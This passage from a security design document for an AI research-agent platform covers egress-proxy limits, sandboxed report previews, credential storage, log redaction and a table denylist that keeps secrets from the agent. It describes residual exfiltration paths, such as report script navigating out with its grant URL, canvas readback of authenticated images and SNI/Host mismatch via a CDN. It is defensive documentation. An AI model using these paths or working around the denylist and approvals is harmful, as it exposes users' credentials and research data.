  can name an allowlisted host in `CONNECT` and SNI and a different one in the
  encrypted `Host` header; a CDN that serves both will route it. Plain HTTP is
  checked (`Host` must match).
- The token is in the worker's environment. Code in the Cell (the intended
  client) can read it, and so can same-UID processes on the machine, which are
  inside the operator trust boundary already. It grants only what the
  allowlist grants, and dies with the kernel.
- An open tunnel outlives a policy change. A switch to `off`, a category turned
  off or a `host_only` Skill loaded applies to the next connection; one already
  established runs until it closes or idles out.
- The proxy dials directly. A proxy saved on Settings → Network (for package
  installs) is not chained, so on a network that only allows egress through a
  corporate proxy the kernel proxy's connections fail (`connect_failed`, 502).
- DNS for an allowed host is resolved by the daemon. Only allowlisted names, and
  in `ask` mode names the user approved, are ever resolved, so the proxy offers
  no DNS channel for arbitrary names.
- An approval wider than "once" outlives the Cell that asked. "Once" on the
  proxy's card covers that Cell alone and the next Cell asks again
  (R1-NET-1). An answer for the session, the project or always is a standing
  rule: it covers that host for every later Cell in its scope, including one
  the user did not watch being written, until the rule is removed in
  Settings → Permissions or revoked on the Network page. A "deny" given on
  the card is remembered for the session until the daemon stops.
- On Linux the unix socket is a shared door. Every single-user sandbox sees
  the host read-only, so every kernel (and every same-UID process) can connect
  to it; what separates one kernel from another, and any of them from an open
  proxy, is the per-kernel token, exactly as with the loopback port on macOS.
- One more process per Linux kernel. The forwarder is a small Python process
  inside the same sandbox and process group as the worker; a Cell can kill it
  (losing only its own network) but cannot use it to reach anything the proxy
  would refuse.

### Executable Artifact previews use a scoped alternate origin

The default Preact Workbench creates an HTML iframe with the empty sandbox
attribute and, on a direct HTTP loopback deployment, asks for an
authenticated `POST /api/v1/artifacts/{id}/sandbox-grant` before navigating
it anywhere; a granted URL is remembered per Artifact version until shortly
before it expires, so reopening the same report does not mint again. The
alternate origin is the other loopback hostname (`127.0.0.1` ↔ `localhost`)
at the daemon's port; no second listener is started. On any other origin, and
whenever the grant is refused, the frame loads the inert app-origin preview
(`/preview/<artifact-id>` or `/preview/<version-id>` for an exact version)
instead. There is no client-side origin override: the client derives the one
alternate origin from its own location and accepts a grant only for exactly
that origin.

A signed grant binds a nonempty Artifact root frame, the selected Artifact
version, an expiry, the minting app origin, and the exact alternate origin
where it may be spent. Its default lifetime is one hour. The URL is
`/sandbox/<grant>/preview/<artifact-id-or-filename>`: a relative image or script
URL retains the grant in its path. Grant routes accept only reads of Artifact
bytes in that frame; they expose no API or app shell and neither require nor
set a session cookie. Missing, forged, expired, cross-frame, and wrong-Host
grants return 404. In particular, changing the preview URL's hostname back to
the app hostname cannot return executable Artifact bytes. The only permitted
framing ancestor is the origin that minted the grant. A grant request that
presents the daemon's own session cookie (`os_token`, or the team login
cookie) is also refused with 404: the legitimate spend is the cross-site
subframe load, on which a `SameSite=Strict` cookie is never sent, so a cookie
can only mean a grant URL opened top-level on a loopback name that also holds
a session -- the one browsing context in which the executable document could
load that name's authenticated API as a same-site subresource (an `<img>` of
another frame's file, readable through a canvas) and then navigate itself
away with the bytes. Cookies of other local applications on the same
hostname are not the daemon's and do not count. The cookie is read by
scanning the raw header, because a cookie parser that abandons a malformed
pair would let the previewed document hide the credential behind one it sets
itself. This closes the reachable path -- a grant URL opened from the address
bar or a bookmark, where the cookie is sent -- rather than every path: a
cross-site top-level navigation withholds a `SameSite=Strict` cookie from the
navigation itself while the loaded document's own same-origin subresources
still carry it. Nothing in the Workbench links a grant URL that way, and the
response grants no popup or top-navigation sandbox permission, so the
document cannot arrange it; the residual below still applies.
The main document remains pinned to the selected captured version. Sibling
resources resolve by ID or an unambiguous filename within that frame and use
their current captured versions; this is not a frozen multi-file bundle. The
inert `/preview/` route answers a report's relative reference by the same
frame-scoped rule when the request's same-origin `Referer` names the report,
so a figure does not render in one preview mode and 404 in the other.
All served bytes must pass snapshot checksum verification, and a missing or
damaged snapshot does not fall back to a mutable workspace file.
An exact-version read (`/api/v1/artifacts/versions/<version-id>`,
`/preview/versions/<version-id>`) larger than the in-memory limit is hashed in
full once; after that the daemon serves the same file without hashing it again
while its device, inode, size, mtime and ctime stay those it verified (up to 64
files, each last changed at least two seconds before that check), re-checking
them after every chunk it sends. Until the daemon restarts, such a file is no
longer checked for bytes changed on disk with no timestamp moving (a failing
disk) or for a second write through a shared mapping within one dirty-page
cycle, which Linux does not stamp. A file put back after its Artifact was
deleted, and the new snapshot of a restored version, are hashed in full.

The granted response and upgraded iframe use
`sandbox="allow-scripts allow-same-origin"`. This lets a report execute its
inline JavaScript and load granted sibling images, styles, and scripts while
remaining cross-origin with the Workbench. The response CSP blocks `fetch`,
XHR, WebSocket, form submission, external script/image/style resources,
plugins, and base-URL changes; it grants no popup or top-navigation sandbox
permission. This is narrower than a general web runtime: reports that fetch
JSON or third-party libraries need to package their data and dependencies
locally. Ordinary `/preview/` and Artifact-byte URLs on the app origin retain
`script-src 'none'` and the response sandbox, including direct navigation.
Ketcher is authenticated first-party UI and stays on the app origin, with
same-origin framing and API access.
Its pinned upstream runtime requires JavaScript string evaluation. Only the
exact `/static/vendor/ketcher/index.html` document receives a `script-src`
policy with `'unsafe-eval'`; it still loads scripts only from the same origin
and does not permit inline script. The `/ketcher` wrapper, main app shell,
and all Artifact response policies keep their existing evaluation limits.
This exception trusts the vendored editor's runtime and is not granted to
model-authored HTML.

**This is not a browser egress or per-document isolation guarantee.** Artifact
JavaScript can read its grant from `location.pathname`, and CSP fetch/form
directives do not prevent an iframe from navigating itself to an external URL
carrying that grant or report data. `Referrer-Policy: no-referrer` on grant
responses prevents automatic referrer disclosure, not explicit disclosure by
the report. A leaked grant remains a bearer read capability until expiry for
anyone able to reach the daemon at the bound Host; it is not revoked by a
browser logout. Grants share the alternate browser origin, and a browser that
previously opened the app on that hostname may already have origin storage or
cookies there. Frame scoping is HTTP authorization, not a separate origin for
each report. Host binding closes the navigation back into the current
Workbench's origin; it does not remove these residual risks. Wildcard binds,
remote origins, and unverified reverse-proxy topologies therefore receive no
executable preview grant. Keep the daemon loopback-bound and treat grant URLs
as sensitive, temporary links.

### PDF previews are first-party blobs

The Workbench shows a PDF by reading its bytes through the same bounded,
cancellable preview read as an image, minting a `blob:` URL typed
`application/pdf`, and framing that blob. The shell's `frame-src` therefore
admits `blob:` beside `'self'` (and the sandbox origin). This widens framing to
documents the app itself created and nothing else: a blob URL can only be
minted by script running on the app origin, and `script-src 'self'` keeps that
to the shipped bundles. The PDF frame carries **no** `sandbox` attribute:
Chromium will not run its PDF viewer in a sandboxed frame (any `sandbox`
value sets the "sandboxed plugins" flag, which no token lifts), so a sandboxed
PDF frame only ever showed an error page. The frame never loads an Artifact
URL: its document is the typed blob, which the browser hands to its PDF viewer
and never parses as HTML, so PDF content cannot run script on the app origin.
The alternative -- framing the app-origin Artifact URL, whose response keeps
`sandbox allow-same-origin` and `script-src 'none'` -- was not taken: it would
bypass the preview read budget and cancellation, and a PDF stored under
another content type would turn the preview into a download. Untrusted
Artifact and grant responses still frame nothing (`default-src 'none'`).

### The Notebook REPL is off by default

The web UI's right-hand Notebook is a **read-only execution trace** by default:
it shows the code the agent ran and its output, and its notice turns manual
cells on with one button when the reader may change the switch (otherwise it
opens Settings on it). Manual cells (the REPL) are a switch in Settings → General, off by
default and persisted in the settings store (`GET`/`PUT /notebook/settings`).
In team mode only an admin can change it, because it lets every member run
arbitrary code from the Notebook panel; members can read it.
`OPENAI4S_NOTEBOOK_REPL=1` still forces it on, and then the switch cannot turn
it off. With it off, the mutating `kernel/*` routes (`execute`, `restart`,
`stop`, `start`, `interrupt`) return `403`; `kernel/install` remains available
because it backs Settings → Compute, and `kernel/env` because choosing the
session's Python/R environment (session options menu) runs no code — only the
session's owner or an admin may change it. When enabled, the
input is multiline, selects Python/R, and appends a new immutable Cell through
the same FIFO execution coordinator as Agent work. Interrupts
must carry the exact `execution_id`, `owner.kind`, and `owner.id`; broad
session-level SIGINT is rejected.

Provider-native JSON control tools — deterministic list/read/glob/grep/web/env/
edit/write and orchestration capabilities — route through the same policy
envelope as `host.*` Cell calls. Their public schema, approval metadata, and
real behavior live together in named `Tool` subclasses. The legacy fenced
`tool`-block syntax is compatibility-only and is not the advertised action
surface.

There is no registered shell tool. `host.bash` asks the Host to authorize the
exact command hash, canonical cwd, active worker generation, challenge, and
short expiry; detected domains are checked during authorization. The session
frame ID is retained for audit, not as an additional consume-time token
binding. The worker validates and consumes that random token once before it
starts `subprocess`; the Host never executes the shell. Static command/egress
checks remain defense in depth, and the redacted result plus a bounded
workspace diff enter the audit/step records. A missing, expired, reused,
wrong-generation, or mismatched token fails closed.

User-authored Skills are likewise separated from bundled trust. Host/Web writes
are confined to personal or project Skill roots, reject symlink/path escapes,
and cannot shadow a bundled directory. User-space frontmatter cannot promote a
document to the trusted `openai4s` origin; the normal Host authoring workflow
uses an explicit publish transition from `draft` to `personal`. A model's Host
edit asks by default because both `SKILL.md` and `kernel.py` become executable
inputs to later turns. In team mode the Host lifecycle is admin-only even for a
project member; deliberate human project mutations remain on the authenticated
HTTP project boundary.

### Secret reads and secret logs

The agent can introspect its own SQLite store through the read-only `host.query`,
so secret-bearing and internal-control tables are **denylisted** and never reach
it:

- The denylist covers `settings` (live/saved model credentials), `connectors`,
  `memories`, `host_call_log`, permission rules/requests, raw Action Ledger and
  execution-attempt tables, kernel generations, capability state/manifests,
  branches/checkpoints/snapshot operations, and the Recovery Journal.
  `host.query.schema()` hides the same set. The check runs against a copy with
  single-quoted string literals and comments stripped, so a denied word only
  inside a literal (for example `SELECT 'settings' AS note`) is not falsely
  rejected, while an identifier-quoted table reference (`FROM "settings"`)
  still trips it.
- Because the denylist is a table-name match, a query that reads the unrelated `agents.connectors` *column* is also refused; no bundled skill relies on that read.
- `projects.folder_path` (a linked project's absolute host path) reads as `NULL` from agent SQL and is absent from `host.query.schema()`, so a cell cannot learn where the folder is and open files the read-only project tools refuse. `SELECT * FROM projects` keeps working.

Credential values passed to `host.credentials.set(name, value)` are held only in an in-memory vault (never persisted). To keep that true end to end, the **RPC audit log** redacts them: `credentials_get` / `credentials_list` are not logged at all, and `credentials_set` is logged for audit **with its args redacted** — the plaintext value never enters `host_call_log`. The replay tape recorder likewise skips `credentials_set`, so an exported notebook cannot carry a plaintext credential. `host.judge` is a different projection on the same log: `args_preview` keeps a template id only when the judgment registry resolves it and replaces state and params with fixed markers (`<redacted judge state>`, `<redacted judge params>`). The call stays on the replay tape, and `result_preview` stays. `result_digest` stays too, except for a soft-fail error, which is stored without one.

### Local project folder roots

A project's linked folder is a read grant: the project tools can list, search,
read and import anything under it that the daemon's account can read, except
credential paths and the `.openai4s/` history directory. Grants exist only on a
standalone loopback daemon, and the folder must be inside an allowed root: the
home directory, the system temporary directory (`TMPDIR`) and `/tmp`, the
mounted-volume directories, or `OPENAI4S_PROJECT_ROOTS`. `/`, `/etc` and other
system directories are refused. Containment is checked on the canonical path,
so a link inside a root that points outside it is refused, and later reads
re-check the root and walk it with no-follow descriptors.

`/tmp` is a root because that is what people mean by "the temporary
directory". On Linux the system temporary directory usually is `/tmp`, so it
was already allowed; on macOS `/tmp` is `/private/tmp`, not the per-user
`TMPDIR`, and a folder there was refused. It adds no exposure the home
directory and `TMPDIR` lack: reads stay
within the daemon account's own permissions, and the history archive is written
with no-follow opens, `0700` directories and `0600` files. Other local accounts
can write to `/tmp`, so link a folder you created there, not one another
account owns, as you would on a shared mounted volume.

### Correlation IDs and structured logs

Every HTTP request carries an id
([`observability.py`](../openai4s/observability.py)). A client-supplied
`X-Request-Id` is honoured — bounded to 64 chars and stripped to
`[A-Za-z0-9-_]`, so it cannot forge a log line or inject a header — otherwise
one is generated. It is echoed back in `X-Request-Id` and held in a `ContextVar`
so anything reached from the request, including a thread it spawns, can stamp
the same id without threading a parameter through every call.

Structured logs are **off unless `OPENAI4S_STRUCTURED_LOGS=1`**: turning them on
by default would change what every existing deployment writes to disk. When on,
each event is one JSON object per line on stderr.

One thing is written regardless of that switch. A failure shown to a user
carries a support ID and a deliberately generic sentence, so every such ID also
gets one line in `<data_dir>/logs/support.log` (owner-only, two rotated
generations of 1 MiB): the time, the ID, the surface, the exception category,
the stable code and status, and where in the code it came from. It holds text
only when this codebase wrote it (a refusal the client was sent, or the
missing-credential message); an unknown exception's own message is never
rendered there, for the same reason it is not shown. `grep <id>` on that file
is how an ID is looked up. The diagnostics bundle collects it with the other
logs.

The operational event log is also on by default, independent of
`OPENAI4S_STRUCTURED_LOGS`: `<data_dir>/logs/events.log`, one JSON object per
line, owner-only, rotated at 5 MiB with three older generations kept
(`events.log.1` … `.3`). It records only the daemon's start and stop, each
model-call attempt (start, end, duration, attempt number, retry with its delay,
the stop reason, and a closed failure reason such as `timeout`,
`rate_limited`, `auth`, `server_error` or `unreachable`), native tool errors
(tool name, a closed reason, duration), approval waits (decision id, host
method, outcome, how long it waited), kernel spawn and exit (worker pid,
kind, generation, exit code) and each egress-proxy decision for a Cell
(`kernel.egress`: the host and the verdict, such as `allow` or
`deny:not_allowlisted`; never a path, header or token), plus the
`unhandled_exception` line. The
emitters pass ids, sizes, durations and reason codes only: never a prompt, a
message, an error's text, a command, a target path, a key, a token or file
contents, and every value still goes through the shape redaction below and
loses home-directory and user@host identities. It never creates a data
directory to log into. `openai4s logs` prints it (`--follow` keeps printing);
`OPENAI4S_LOG_FILE=0` turns it off. The diagnostics bundle collects it with the
other logs.

Redaction is by **value shape, not field name**. A denylist of key names is not
evidence that a log has no secrets in it — a credential stored under an
unremarkable key is precisely the one such a rule misses. So any long, opaque,
mixed-class string is replaced by `<redacted:<fingerprint>>` wherever it occurs,
including nested, alongside the obvious key-name matches. The fingerprint is
stable and non-reversible, so two lines about the same secret remain
correlatable without either revealing it. Paths, URLs, and short identifiers are
deliberately preserved — redaction that eats the useful fields makes the log
worthless, and a worthless log stops being read.

**Prompts and research data are never logged by this path.** There is no
`log_prompt` helper, and the request log records the path only, never the query
string. The model's messages and the kernel's data are the likeliest carriers of
a user's unpublished work, so the default is that they have no route out through
here at all.

**Retention is bounded by construction.** `diagnostics.rotate_log` rolls a log
at 8 MiB and keeps 3 generations, deleting the oldest — a size rather than a
duration, because a daemon can be quiet for a week or chatty for an hour and
bytes are what actually run out. Unbounded logs are not a neutral default; they
are a slow disk-full that arrives at the least convenient moment.

**`openai4s diagnostics`** writes a redacted bundle for a bug report: postures
and versions, how the most recent turns ended, plus log tails. The database is
never included — it holds research work and, until every credential is brokered,
secrets — and the manifest names what was left out, so nobody is tempted into a
second, manual, unredacted collection. Log lines pass through
`observability.redact_text`, which scans *word by word*: `redact` asks whether a
whole value is a credential, which is right for a field and wrong for a log line
where a token sits mid-sentence. An earlier version of the bundle passed the
structured lines and leaked the plain one.

The log tail it collects is `logs/app.out` — the file every packaged launcher
redirects the daemon's stdout and stderr into, and therefore where structured
events land, since they are written to stderr. An earlier version globbed
`*.log*`, which matches no file the product writes, so a bundle from a real
install carried postures and versions and *no logs at all*, with a manifest
that listed what it did include and so read as complete.

A credential inside a **URL** needs its own pass. `redact_text` scans word by
word and a URL has no spaces, so the whole thing arrives as one word — and
`_looks_opaque` deliberately answers "not a credential" for anything starting
`http://`, because fingerprinting every URL would gut the log. The secret is
*inside*, in a query value or a path segment, so URL-shaped words go through
`observability.redact_url`, which keeps the parameter name as provenance and
fingerprints the value. Daemon startup no longer prints that shape: the
listening line and the gateway notice omit the access token. The packaged
launchers still redirect stdout and stderr into `app.out`, which the bundle
collects. A `?token=` URL in the log, from an older line or from a cell, is
still fingerprinted.

What leaves in the bundle is decided **deny-by-default**, and that is a
different layer from the redaction above. `redact`/`redact_text`/
`redact_identities`/`redact_url` make the *local* operator log safer to read,
and the log keeps its richness on disk. The archive is narrower, because it is
the thing standing between a user's disk and a public issue tracker:

- a **structured** line survives only as an allowlist of known keys, and every
  key is checked against a **closed set written down in source** — not against
  a pattern. That distinction took three attempts to get right, and each wrong
  answer was the same mistake at a smaller scale. First one shared "short
  enough" regex, which admitted spaces, `/` and `.`: prose in `detail`, a path
  in `surface`, a command in `status`. Then per-field *patterns*, which
  admitted `PRIVATE_COHORT_ALPHA_SEVEN` — a legal identifier with no digits, so
  it satisfies every identifier rule and never reads as opaque. **Syntax is not
  provenance.** Now `event` and `surface` are the vocabularies this repository
  emits, `exception` is a category from a named set of exception types, `level`
  and `status` are enums, `detail` is one fixed sentence, and a variable id
  (`request_id`, `correlation_id`) is *always* fingerprinted — even though the
  daemon generates those, because the archive reads them out of `app.out` and a
  line in a file can carry any 16- or 32-hex string. Support loses nothing: the
  fingerprint of the id a user quotes matches the one in the archive.
- a **file name** is not metadata either. Log members are numbered by the
  archive (`logs/log-0001.json`) and the MANIFEST lists only those generated
  names, because a log named after a token puts it in two places no content
  scrubber looks: the ZIP member name and the listing.
- an **unstructured** line is never shared verbatim at all. `app.out` is the
  daemon's whole stdout and stderr — every `print`, every `traceback.print_exc`,
  every dependency's chatter — and no pattern set makes arbitrary text safe. The
  archive carries a count, a classification and a fingerprint instead.
- `report.json` is built to a **declared schema** whose leaves are closed sets,
  numbers, or reductions — never patterns. `machine` is the real architecture
  set, `platform` and `backend` are enums, a version keeps only its parsed
  numeric components (`6.5.0-15-generic` → `6.5`, `3.privatecohortalpha` → `3`)
  and a migration name is fingerprinted rather than enumerated, because an
  enumerated set of names would go stale *silently* the day someone adds one.
  `json.dumps(..., default=str)` is gone, unknown keys are counted rather than
  rendered, and nothing calls `str()` or `repr()` on a value **or a key**: a
  mapping key can be an object whose `__str__` raises or returns 50 MB.
  A reduction can also lose the one fact that mattered: WSL 2's release
  `6.6.87.2-microsoft-standard-WSL2` leaves as `6.6.87`, so whether the kernel
  is WSL's travels as its own boolean, `wsl`, and the strings it was read from
  do not. The `openai4s` version falls back to `openai4s.__version__` when no
  installer metadata exists; the `unknown` it used to report is not a version,
  so a WSL user's bundle arrived without one.
- a **turn's stop** travels as codes, never as the conversation. A bundle
  attached to "it stopped after two steps" used to say nothing about the stop,
  because the reason lives in the database the bundle refuses to ship.
  `report.json` now counts how the last 20 top-level turns ended, read through
  the same `mode=ro` handle the schema probe uses: the terminal `reason`
  (`no_progress`, `max_turns`, `llm_stream_timeout`, …), a no-progress stop's
  `progress_reason` (`same_action`, `consecutive_malformed`, …) and the wire
  family each turn's provider speaks (`openai`, `anthropic`, `gemini`,
  `responses`). Each is a member of a set written down in `diagnostics.py`;
  anything else is counted as `other` or `unknown`. The provider id and the
  model name are not reported, because an operator names both, and a delegated
  child's own stops are left out, so one fan-out cannot crowd the user's turns
  out of the window. A test reads every stop reason the source can record out
  of the code and fails when the set is missing one, so a new reason cannot
  quietly arrive as `other`.

`record_diagnostic` is the source, and it no longer renders the exception.
There is no redacted rendering of `str(exc)` on the record, because a rendering
is the one operation an unknown exception influences and it can be arbitrary,
enormous, or itself raise. The record carries the surface, the exception's
class **category** — the nearest ancestor in a set of exception types this
repository names, so `type("PRIVATE_COHORT_ALPHA_SEVEN", (RuntimeError,), {})`
reports `RuntimeError` and the caller's own string never appears — and an
`error_class` fingerprint derived from the *type*, so two
occurrences of the same failure remain recognisably the same failure and a
support ticket quoting a `request_id` still leads somewhere. The same rule
applies to the agent's observation when an environment switch fails, and to the
two posture probes in `security_posture`, which report an `error_type` rather
than an exception message.

An earlier version of this section said a shell command quoted inside a failure
was "deliberately not removed" because the bundle is operator-facing. That was
wrong on its own evidence: the same change made `app.out` the file the bundle
collects, and once an artifact leaves the machine "operator-facing" is not a
property it still has.

**A Session package is a different boundary from the bundle.** The user
chooses one session and sends its full content — conversation, code, outputs,
files — so the package cannot be deny-by-default the way the bundle is. Its
optional runtime evidence (`runtime/*.json`, see `docs/architecture.md`,
*Runtime evidence in Session packages*) still keeps what is not the user's to
send out of it:

- **no endpoint URL, host or port.** A model endpoint is a class
  (`loopback`/`private`/`hostname`/…), whether it is the provider's default,
  and a truncated SHA-256 fingerprint of its origin — a relay's host name
  belongs to whoever runs it;
- **no credential.** Known secret values from the environment and the settings
  broker are replaced rather than refused, so a host-call preview that quoted a
  key cannot make the user's whole export fail; the manifest-wide secret scan
  still runs, and a member that would still carry secret material is dropped
  and recorded as `omitted`;
- **no permission payload** (`payload`, `pattern`, `message`,
  `resolution_context`) and no compacted message slice;
- **no content of a file the package refuses as a file.** Artifact and
  workspace export drop `.env`, `credentials.json`, `*.pem` and the rest by
  name; an activity card (a Writing card holds up to 6,000 characters of what
  was written), a host-call preview or a child-ledger entry that names such a
  file — a preview is also judged by its row's resource keys, and a truncated
  `write_file`/`edit_file` preview is withheld outright, since the cut can drop
  the path and keep the body — travels with its payload withheld, so a secret the pattern scrubber
  cannot recognise is not shipped through the evidence instead;
- **no free-text failure.** A delegated child's `error` and a compute job's
  `reason` are stored as `str(exc)` — provider bodies, relay URLs, host names —
  and travel as a kind (`llm_http_502`, `StreamTimeoutError`, `text`), a length
  and a fingerprint; a child's model-endpoint override travels as endpoint
  facts;
- **no exception text.** A failed turn's `error.detail` holds its category,
  the same `error_class` fingerprint `record_diagnostic` logs, the type chain,
  closed LLM codes and flags, and code locations inside `openai4s/` —
  stdlib frames by relative path, anything else by base name, never an
  absolute path;
- the daemon's data directory and the user's home directory are shortened to
  `<data_dir>` and `~` in these members; a username is not diagnostic.

`DIAGNOSTICS.md` and `runtime/diagnosis.json` reproduce no message, argument,
Cell source, output, path or URL — counts, recorded codes, tool and method
names, exception *type* names and durations only — but they do name the model,
the provider and tool names, which is why the page says so at the top.

### Credentials at rest

Model and search credentials are held by a **SecretBroker**
([`security/secret_broker.py`](../openai4s/security/secret_broker.py)): the row
stores an opaque reference and the value lives in the system keychain. New
references use
`secret://v2/<store-namespace>/<scope>/<name>`; the namespace is a
domain-separated digest of the canonical database path, not the path or any
credential. Thus two data directories cannot overwrite the same physical
Keychain or Secret Service slot, and copying a database does not copy authority
to its credentials. The reference is not derived from the value, so it is safe
to log and safe to sit in a row. Covered today: `llm_api_key`,
`tavily_api_key`, `you_api_key`, `specstream_api_key`, `tinyfish_api_key` (scope `search`), the shared `agent_plan_key`
used by DataPro and Doubao Search, `ollama_web_api_key` (scope `ollama_web`),
`typesafe_api_key` (scope `judgment`), the per-profile `api_key` of every saved
model profile, every connector `env` value, and a BYOC provider's declared
`secret_env` saved from Settings → Compute (scope `compute`, row
`compute_secret_<name>`; the daemon's environment still wins, and the value
reaches the provider helper only over its stdin credential channel), and the
object-storage access key id and secret used by "Export to cloud storage"
(scope `object_storage`; they sign the upload and are never returned).

Legacy v1 system-keychain references contain no Store ownership evidence. They
are never read, claimed, or deleted automatically; the UI reports the
credential absent and the user saves it again into the v2 Store namespace.
This deliberately leaves the ambiguous legacy slot untouched because another
data directory may still use it. DB-local plaintext v1 slots remain readable,
as do explicitly process-global environment variables.

Connector env brokers **every** value, not only the credential-shaped ones.
Choosing by variable name would mean a regex over names — the same name-based
heuristic the confined compute runtime's README warns about, where "a secret
stored under an unrecognized name is not removed". A connector's env is small,
the UI only ever shows the names, and a benign `MODE=prod` in the keychain costs
nothing next to one missed `TOKEN_FOR_X`.

A reference is a truthy string that is not a key, which sets one trap worth
knowing about: `if profile["api_key"]:` reports a revoked credential as present,
and handing that field to a provider fails auth in a way that looks like a bad
key. Every read goes through `resolve_profile_key` /
`Store.get_secret_setting`, which resolve the value and report absence honestly.
Deleting a profile deletes its credential, so a removed endpoint does not leave
its key in the keychain with nothing left that refers to it.

| mode (`OPENAI4S_SECRET_STORE`) | behaviour |
|---|---|
| `auto` (default) | System keychain (verified by a **real round-trip self-test**), else environment injection. If neither is available, **fail closed** — refuse to handle credentials at all. |
| `keychain` | Keychain only. Fail closed. |
| `env` | Environment injection only. Fail closed. |
| `plaintext` | Store in the database in the clear. Never implicit; asked for by name. |

**`auto` fails closed rather than degrading.** It used to fall through to
plaintext with a warning, which inverted the risk: the deployment least able to
protect a secret — a Linux server, with neither a keychain nor a session bus —
was exactly the one that silently got none, while a laptop that needed it least
got the keychain. A warning printed at boot is not a control; it scrolls away
and the credential stays in the clear.

**Servers supply credentials through the environment.** The preferred variable
is `OPENAI4S_SECRET_V2_<STORE_NAMESPACE>_<SCOPE>_<NAME>`. Existing
`OPENAI4S_SECRET_<SCOPE>_<NAME>` variables (for example,
`OPENAI4S_SECRET_LLM_LLM_API_KEY`) remain an explicit process-global fallback,
so an upgrade does not silently change an operator's deployment contract. Set
either from systemd's `EnvironmentFile`, a Kubernetes Secret, or whatever the
config management already owns; set `OPENAI4S_SECRET_ENV=1` to opt in before any
are configured. **Nothing is written to disk** — stronger than the keychain
case, not a fallback from it. It is read-only on purpose: if the environment
owns the secret, the app must not overwrite it behind the operator's back, so a
write attempt fails with the exact preferred variable name to set.

An injected credential resolves **with no settings row at all**, which is the
only state a fresh server can be in: nothing can put the reference row there,
because `put` refuses by design and migration has no plaintext to move. A
resolver that stopped at an empty row made the variable dead on any data
directory that had never had a key saved through a writable backend — and
nothing raised, so the symptom was only that the UI reported the model as
unconfigured. `resolve_setting` therefore asks a **read-only** backend for
`<scope>/<key>` when the row is absent, the scope coming from the same
`SETTINGS_SECRETS` table migration uses. Read-only specifically: behind a
writable backend an empty row is the app's own answer, and since clearing a key
swallows a failed delete, going to the backend anyway would let a revoked
credential come back to life.

The reference it builds carries this Store's **namespace**, i.e. the same v2
reference `put` would have written. That is not a detail: a v1 reference
reaches only the plain `OPENAI4S_SECRET_<SCOPE>_<NAME>`, while the refusal an
operator sees when the UI declines to save a key names the namespaced
`OPENAI4S_SECRET_V2_<NS>_<SCOPE>_<NAME>`. Built the v1 way, following that
instruction exactly still resolved to nothing — the same dead end one spelling
over. The v2 path tries the namespaced variable and falls back to the plain
one, so both work; the plain form is the portable one, since a namespace is
derived from the data directory's real path and a Secret written against one
data directory would not resolve after the volume moved.

The corollary is that clearing an injected key from the UI does not unset it —
the environment owns that value, and the settings route reports the
`has_api_key` it re-reads afterwards rather than claiming the clear took.

Backends are driven through the system CLIs, because the core is stdlib-only and
cannot depend on `keyring`: `security` on macOS, `secret-tool` (Secret Service)
on Linux desktops. The value is fed on **stdin, never argv** — `security`'s own
help says "Use of the -p or -w options is insecure", and a value on the command
line is readable by any local `ps` for the life of the call. Presence of the CLI
is not treated as availability of a keychain: a locked keychain or a missing
session bus fails only at first use, so the broker proves a round-trip before
trusting a backend with a real secret.

There is deliberately **no obfuscated-file backend**. Base64, XOR, or a
hand-rolled cipher over a key stored beside the ciphertext is not a boundary; it
is a plaintext store described in words that suggest otherwise.

Existing plaintext keys migrate on daemon start, ordered **write → verify by
reading back → replace the row with a reference**. Every prefix of that is safe
to be interrupted at: crash after the write and the plaintext is still
authoritative and the next start retries. The verify step reads the value back
and compares it, because a write that did not raise is not evidence the value is
retrievable — and a reference that resolves to nothing is worse than the
plaintext it replaced. A key that cannot be migrated stays plaintext and keeps
working, reported on stderr.

Still outstanding, and stated plainly rather than left implied:

- **Windows has no system-keychain backend**, so `auto` fails closed unless
  environment injection is configured. Plaintext remains available only when
  the operator explicitly selects `OPENAI4S_SECRET_STORE=plaintext`.
  `security` and `secret-tool` cover macOS and Linux desktops; DPAPI would need
  a `ctypes` shim.
- **The file mode is the only barrier for what is not yet migrated.** The data
  dir is `0700` and the database `0600` (see the table above), which removes the
  trivial read by another local account — but a mode is not encryption.
- **Rotation and recovery have no owner yet.** Nothing re-keys or expires a
  stored credential, and a keychain entry deleted out from under the app reports
  as "not configured" and must be re-entered.

**Settings → Credentials (G-94)** lists every credential above in one place —
its name, whether it is set and whether from a saved value or the server's
environment, and the page that manages it — from
`openai4s/credentials_inventory.py`, without moving or copying any of them and
never with a value. It saves only the credentials that had no page (a GitHub
token, a Semantic Scholar key, literature-access keys, custom entries), through
the same broker under scope `credentials`. A saved-here key is used by the
daemon alone: `host.web_fetch` to exactly the one HTTPS API host a key is for
(`api.github.com`, `api.semanticscholar.org`, …) gets it as a request header,
added per redirect hop only while the hop is still that host, so the key never
enters a kernel, a cell's output, the model's context or a log. A custom entry
is stored and listed only. The routes are an operator's (`403 admin_only` for a
team member), and `tests/test_credentials_page.py` asserts on canary bytes that
no response carries a saved value.

What *is* enforced throughout is that credentials do not leave over the API:
connector and model-profile responses are allowlist projections (`env_keys` /
`has_api_key`, never the values), covered by canary regressions in
`tests/test_secret_canary.py` that assert on the secret's bytes rather than on
field names.

### Background-cell receipts

A Web session's background cell (`host.exec_background` / `exec_background`) writes a row to `background_exec_receipts` before the worker starts. The row keeps the code's SHA-256 and character count. The submitted source is not stored, although a failed cell's stored traceback, like its printed output, can quote lines of it. Stdout is a head of at most 256 KiB per job, written at least once a second while the job prints. A cleanup pass runs the first time a session runtime in a daemon process uses background execution (`exec_background`, `exec_peek`, `exec_list`, or `exec_interrupt`). After a terminal receipt is written, another pass runs, at most once every ten minutes in that process. Each pass clears the output of each owner's oldest terminal rows until that owner's stored output is within 128 MiB, and deletes terminal rows that ended more than seven days ago. The output quota is per `owner_user_id`, not per table, so in team mode one member's background jobs cannot clear another member's stored output. Between passes the table can run over either limit. The table is on `QUERY_DENYLIST`, so agent SQL cannot select it, and session deletion removes the rows with the session. The data directory is mode `0700` and the database file is mode `0600`, which is the file-permission boundary for this output. A CLI or sub-agent job stays in process memory and reports `persistent: false`. A restarted daemon does not resume, reattach, or replay the worker. An unfinished row reads as `outcome_unknown` when another daemon recorded it, and also when this process no longer holds the job. A worker that outlives a crashed daemon, which can happen where the sandbox does not tie its lifetime to the daemon, is not reattached and its later output is not recorded.

### A delegated child's model credential follows its endpoint

A delegation spec may override a child's model -- `model` as a model id, or a
mapping of `provider` / `model` / `base_url` / `max_tokens` / `temperature` /
`timeout_s`, plus a top-level `provider` -- from a Python Cell
(`host.delegate({"request": …, "model": {…}})`), from a `delegate_task` request,
or from a stored specialist profile's overrides (`_with_profile_overrides` in
